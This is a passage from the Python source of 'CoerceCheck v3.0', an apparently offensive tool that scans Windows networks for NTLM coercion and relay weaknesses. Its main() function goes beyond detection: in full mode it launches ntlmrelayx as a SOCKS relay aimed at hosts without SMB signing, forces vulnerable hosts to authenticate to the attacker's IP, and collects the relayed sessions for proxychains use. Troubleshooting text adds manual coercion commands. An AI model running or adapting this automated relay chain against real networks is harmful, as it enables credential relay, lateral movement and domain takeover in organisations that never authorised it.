            tech_cell(r, "ShadowCoerce"),
            best,
            risk_b,
        )

    if coercible:
        console.print(Panel(coerce_tbl, border_style="red", padding=(0, 1)))
    else:
        console.print(Panel(Text("  ✅ No coercible hosts found — all targets appear patched.", style="green"),
                            title="[green] COERCIBLE HOSTS [/green]", border_style="green"))
    console.print()

    # ── Table 2: RELAY-READY HOSTS ───────────────────────────────────────────
    relay_ready = [r for r in all_results if r and r.get("reachable") and
                   r["ntlm"].get("smb_signing") is False]

    relay_tbl = Table(
        box=box.ROUNDED, header_style="bold yellow", border_style="yellow",
        padding=(0, 2), expand=True,
        title="[bold yellow]  🟡 RELAY-READY HOSTS  —  SMB Signing OFF — can receive relayed hashes[/bold yellow]",
    )
    relay_tbl.add_column("Host / IP",    style="bold white",  min_width=18)
    relay_tbl.add_column("Hostname",     style="dim cyan",    min_width=14)
    relay_tbl.add_column("Domain",       style="dim",         min_width=14)
    relay_tbl.add_column("SMB Signing",  min_width=12, justify="center")
    relay_tbl.add_column("NTLM",         min_width=10, justify="center")
    relay_tbl.add_column("LDAP Signing", min_width=14, justify="center")
    relay_tbl.add_column("AD CS",        min_width=10, justify="center")
    relay_tbl.add_column("OS",           style="dim",         min_width=20)

    for r in relay_ready:
        sign  = r["ntlm"].get("smb_signing")
        ntlm_on = r["ntlm"].get("ntlm_enabled")
        ldap_s  = r["intel"].get("ldap",  {}).get("ldap_signing")   if r.get("intel") else None
        adcs    = r["intel"].get("adcs",  {}).get("adcs_enabled")   if r.get("intel") else None

        sign_b  = Text(" OFF ", style="bold white on dark_orange") if sign is False \
                  else Text(" ON  ", style="bold white on dark_green") if sign is True \
                  else Text("  ?  ", style="dim")
        ntlm_b  = Text(" ON ", style="bold white on red")          if ntlm_on \
                  else Text(" OFF", style="bold white on dark_green") if ntlm_on is False \
                  else Text("  ? ", style="dim")
        ldap_b  = Text(" OFF ", style="bold white on dark_orange") if ldap_s is False \
                  else Text(" ON  ", style="bold white on dark_green") if ldap_s is True \
                  else Text("  ?  ", style="dim")
        adcs_b  = Text(" YES ", style="bold white on red")         if adcs \
                  else Text("  NO ", style="dim")                  if adcs is False \
                  else Text("  ?  ", style="dim")

        relay_tbl.add_row(
            r["label"],
            r["ntlm"].get("hostname", ""),
            r["ntlm"].get("domain",   ""),
            sign_b, ntlm_b, ldap_b, adcs_b,
            r["ntlm"].get("os", ""),
        )

    if relay_ready:
        console.print(Panel(relay_tbl, border_style="yellow", padding=(0, 1)))
    else:
        console.print(Panel(Text("  ✅ No relay-ready hosts — SMB signing appears enforced everywhere.", style="green"),
                            title="[green] RELAY-READY HOSTS [/green]", border_style="green"))
    console.print()

    # ── Table 3: SAFE HOSTS ──────────────────────────────────────────────────
    safe_hosts = [r for r in all_results if r and r.get("reachable") and
                  r.get("vulnerable_count", 0) == 0]
    if safe_hosts:
        safe_tbl = Table(
            box=box.SIMPLE, header_style="bold green", border_style="green",
            padding=(0, 2), expand=True,
            title="[bold green]  🟢 SAFE HOSTS  —  No coercion technique succeeded[/bold green]",
        )
        safe_tbl.add_column("Host / IP",  style="bold white",  min_width=18)
        safe_tbl.add_column("Hostname",   style="dim cyan",    min_width=16)
        safe_tbl.add_column("SMB Sign",   min_width=10, justify="center")
        safe_tbl.add_column("OS",         style="dim",         min_width=25)
        for r in safe_hosts:
            sign = r["ntlm"].get("smb_signing")
            sign_b = Text(" ON  ", style="bold white on dark_green") if sign is True \
                     else Text(" OFF ", style="bold white on dark_orange") if sign is False \
                     else Text("  ?  ", style="dim")
            safe_tbl.add_row(r["label"], r["ntlm"].get("hostname",""), sign_b, r["ntlm"].get("os",""))
        console.print(Panel(safe_tbl, border_style="green", padding=(0, 1)))
        console.print()

    # ── Unreachable ──────────────────────────────────────────────────────────
    dead = [r for r in all_results if r and not r.get("reachable")]
    if dead:
        dead_tbl = Table(box=box.SIMPLE, header_style="dim", border_style="dim",
                         padding=(0, 2), expand=True,
                         title="[dim]  ⚫ UNREACHABLE HOSTS[/dim]")
        dead_tbl.add_column("Host / IP", style="dim white", min_width=18)
        for r in dead:
            dead_tbl.add_row(r["label"])
        console.print(Panel(dead_tbl, border_style="dim", padding=(0, 1)))
        console.print()

# ══════════════════════════════════════════════════════════════════════════════
# TARGET PARSING
# ══════════════════════════════════════════════════════════════════════════════

def parse_targets(args) -> list:
    targets = []
    for t in (args.target or []):
        try:    targets.extend([str(ip) for ip in ipaddress.ip_network(t, strict=False).hosts()])
        except ValueError: targets.append(t)
    if args.file:
        try:
            with open(args.file) as f:
                for line in f:
                    line = line.strip()
                    if line and not line.startswith("#"):
                        try:    targets.extend([str(ip) for ip in ipaddress.ip_network(line, strict=False).hosts()])
                        except ValueError: targets.append(line)
        except FileNotFoundError:
            console.print(f"[red][!] File not found: {args.file}[/red]")
            sys.exit(1)
    exclude = set(getattr(args, "exclude", None) or [])
    return [t for t in dict.fromkeys(targets) if t not in exclude]

# ══════════════════════════════════════════════════════════════════════════════
# MAIN
# ══════════════════════════════════════════════════════════════════════════════

def main():
    parser = argparse.ArgumentParser(
        description="CoerceCheck v3.0 — Full Auto NTLM Coercion + SOCKS",
        formatter_class=argparse.RawTextHelpFormatter,
        epilog="""
Examples:
  python3 coercecheck.py --scan -f targets.txt --threads 20
  python3 coercecheck.py --full -f targets.txt --attacker-ip 10.0.0.50
  python3 coercecheck.py --full -t 10.0.0.0/24 --attacker-ip 10.0.0.50
  python3 coercecheck.py --full -f targets.txt --attacker-ip 10.0.0.50 --exclude 10.0.0.1 10.0.0.2
        """
    )
    grp = parser.add_mutually_exclusive_group(required=True)
    grp.add_argument("--scan", action="store_true", help="Safe detection only")
    grp.add_argument("--full", action="store_true", help="Full auto chain + SOCKS sessions")

    parser.add_argument("-t", "--target",      nargs="+", metavar="HOST/CIDR")
    parser.add_argument("-f", "--file",        metavar="FILE")
    parser.add_argument("--threads",           type=int, default=10)
    parser.add_argument("--attacker-ip",       metavar="IP",   help="Your Kali IP (listener)")
    parser.add_argument("--exclude",           nargs="+", metavar="IP", help="IPs to exclude")
    parser.add_argument("--socks-wait",        type=int, default=45,
                        help="Seconds to wait for SOCKS sessions after coercion (default: 45)")
    parser.add_argument("--coerce-wait",       type=int, default=5,
                        help="Seconds between coercion triggers (default: 5)")
    args = parser.parse_args()

    if args.full and not args.attacker_ip:
        args.attacker_ip = get_local_ip()
        console.print(f"[yellow][!] --attacker-ip not set, auto-detected: {args.attacker_ip}[/yellow]")

    if not args.target and not args.file:
        parser.print_help(); sys.exit(1)

    render_banner()

    targets = parse_targets(args)
    if not targets:
        console.print("[red][!] No targets.[/red]"); sys.exit(1)

    mode_label = "FULL AUTO RELAY + SOCKS" if args.full else "SCAN ONLY"
    console.print(f"[bold cyan][*][/bold cyan] Mode          : [bold]{mode_label}[/bold]")
    console.print(f"[bold cyan][*][/bold cyan] Targets       : [bold]{len(targets)}[/bold]")
    console.print(f"[bold cyan][*][/bold cyan] Threads       : [bold]{args.threads}[/bold]")
    if args.full:
        console.print(f"[bold cyan][*][/bold cyan] Attacker IP   : [bold]{args.attacker_ip}[/bold]")
        console.print(f"[bold cyan][*][/bold cyan] SOCKS port    : [bold]127.0.0.1:{SOCKS_PORT}[/bold]")
    if args.exclude:
        console.print(f"[bold cyan][*][/bold cyan] Excluded      : [bold]{', '.join(args.exclude)}[/bold]")
    console.print(f"[bold cyan][*][/bold cyan] Started       : [bold]{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}[/bold]")
    console.print()

    start        = datetime.now()
    all_results  = []

    # ── Phase 1+2: Scan ───────────────────────────────────────────────────────
    with Progress(SpinnerColumn(style="cyan"),
                  TextColumn("[bold cyan]{task.description}"),
                  BarColumn(bar_width=40, style="cyan", complete_style="green"),
                  TaskProgressColumn(),
                  TextColumn("[dim]{task.completed}/{task.total}[/dim]"),
                  console=console, transient=True) as progress:
        task = progress.add_task("Scanning all targets...", total=len(targets))
        with ThreadPoolExecutor(max_workers=args.threads) as executor:
            futures = {executor.submit(scan_host, t, args.full): t for t in targets}
            for future in as_completed(futures):
                result = future.result()
                if result:
                    all_results.append(result)
                    with print_lock:
                        progress.stop()
                        render_host(result, show_intel=args.full, show_paths=args.full)
                        progress.start()
                progress.advance(task)

    if not args.full:
        elapsed = (datetime.now() - start).total_seconds()
        render_final_summary(all_results, [], elapsed)
        console.print(f"\n[dim]  Done at {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}[/dim]\n")
        return

    # ── Phase 3: Build coerce/relay lists ────────────────────────────────────
    coerce_list = []
    relay_list  = []

    for r in all_results:
        if not r or not r.get("reachable"): continue

        # Coercible = has at least 1 vulnerable technique
        if r.get("vulnerable_count", 0) > 0:
            best_tech = next(
                (k for k,v in r["techniques"].items() if v["vulnerable"]), None
            )
            coerce_list.append({**r, "best_technique": best_tech})

        # Relay target = SMB signing OFF (can receive relayed hashes)
        if r["ntlm"].get("smb_signing") is False:
            relay_list.append(r)

    if not coerce_list:
        console.print(Panel(
            Text("  No coercible hosts found. All targets appear patched or unreachable.", style="yellow"),
            title="[yellow] Relay Phase — Skipped [/yellow]", border_style="yellow"))
        elapsed = (datetime.now() - start).total_seconds()
        render_final_summary(all_results, [], elapsed)
        return

    if not relay_list:
        console.print(Panel(
            Text("  No relay targets found (SMB signing is ON everywhere).\n"
                 "  Consider checking LDAP relay or ADCS paths manually.", style="yellow"),
            title="[yellow] No Relay Targets [/yellow]", border_style="yellow"))
        elapsed = (datetime.now() - start).total_seconds()
        render_final_summary(all_results, [], elapsed)
        return

    # Determine best relay mode from attack paths
    best_mode = "smb"
    adcs_url  = ""
    all_paths = [ap for r in coerce_list for ap in r.get("attack_paths", [])]
    if any(ap["id"] == "LDAP_RELAY" for ap in all_paths):
        best_mode = "ldap"
    if any(ap["id"] == "ADCS_ESC8" for ap in all_paths):
        best_mode = "adcs"
        adcs_ap   = next(ap for ap in all_paths if ap["id"] == "ADCS_ESC8")
        adcs_url  = adcs_ap["steps"][0].split("http://")[-1].split(" ")[0] if "http://" in adcs_ap["steps"][0] else ""
    # SMB is most reliable default
    if best_mode not in ("ldap","adcs"):
        best_mode = "smb"

    render_strategy(coerce_list, relay_list, best_mode)

    # ── Phase 4: Launch ntlmrelayx SOCKS ─────────────────────────────────────
    ntlmrelayx_ok = bool(
        shutil.which("ntlmrelayx.py") or shutil.which("ntlmrelayx") or
        shutil.which("impacket-ntlmrelayx") or
        os.path.exists("/usr/share/doc/python3-impacket/examples/ntlmrelayx.py")
    )
    coercer_ok = bool(shutil.which("coercer") or shutil.which("Coercer"))

    if not ntlmrelayx_ok:
        console.print(Panel(
            Text("  ntlmrelayx not found.\n\n"
                 "  Install:  pip install impacket --break-system-packages\n"
                 "  Or:       apt install python3-impacket\n\n"
                 "  Attack paths and manual commands are shown above.", style="yellow"),
            title="[yellow] ntlmrelayx missing [/yellow]", border_style="yellow"))
        elapsed = (datetime.now() - start).total_seconds()
        render_final_summary(all_results, [], elapsed)
        return

    if not coercer_ok:
        console.print(f"[yellow][!] coercer not found — raw RPC trigger will be used as fallback[/yellow]")
        console.print(f"[yellow]    Install:  pip install coercer --break-system-packages[/yellow]\n")

    orch = RelayOrchestrator(args.attacker_ip)
    relay_ips = [r["ip"] for r in relay_list]

    console.print(f"[bold red][*][/bold red] Launching ntlmrelayx --socks → {len(relay_ips)} relay target(s)...")
    if not orch.start_relay(relay_ips, mode=best_mode, adcs_url=adcs_url):
        console.print("[red][!] Failed to start ntlmrelayx. Check if port 445 is already in use.[/red]")
        console.print("[dim]    Tip: sudo ss -tlnp | grep 445[/dim]")
        elapsed = (datetime.now() - start).total_seconds()
        render_final_summary(all_results, [], elapsed)
        return

    console.print(f"[green][+] ntlmrelayx running — SOCKS listener on 127.0.0.1:{SOCKS_PORT}[/green]")
    console.print()

    # ── Phase 5: Trigger coercion on all vulnerable hosts sequentially ────────
    console.print(f"[bold red][*][/bold red] Triggering coercion on {len(coerce_list)} host(s) sequentially...")
    console.print()
    orch.trigger_coercion_sequential(coerce_list, wait_between=args.coerce_wait)

    # ── Phase 6: Live SOCKS session table ─────────────────────────────────────
    console.print()
    console.print(f"[cyan][*] Waiting {args.socks_wait}s for SOCKS sessions...[/cyan]")
    console.print()

    deadline = time.time() + args.socks_wait
    with Live(orch.tracker.render_table(), console=console,
              refresh_per_second=2, vertical_overflow="visible") as live:
        while time.time() < deadline:
            live.update(orch.tracker.render_table())
            time.sleep(0.5)

    # Final session state
    console.print()
    console.print(orch.tracker.render_table())

    final_sessions = orch.tracker.get_sessions()
    if final_sessions:
        render_proxychains_guide(final_sessions)
    else:
        console.print(Panel(
            Text("  No sessions captured.\n\n"
                 "  Troubleshooting:\n"
                 "  • Verify --attacker-ip is reachable from victims\n"
                 "  • Check port 445 is not blocked on your Kali\n"
                 "  • Make sure coercer is installed for proper trigger\n"
                 "  • Some DCs may be patched against specific techniques\n"
                 "  • Try manually: coercer coerce -l <your-ip> -t <dc-ip>", style="yellow"),
            title="[yellow] No Sessions Captured [/yellow]", border_style="yellow", padding=(0,2)
        ))

    orch.cleanup()

    elapsed = (datetime.now() - start).total_seconds()
    render_final_summary(all_results, final_sessions, elapsed)
    console.print(f"\n[dim]  Done at {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}[/dim]\n")


if __name__ == "__main__":
    main()
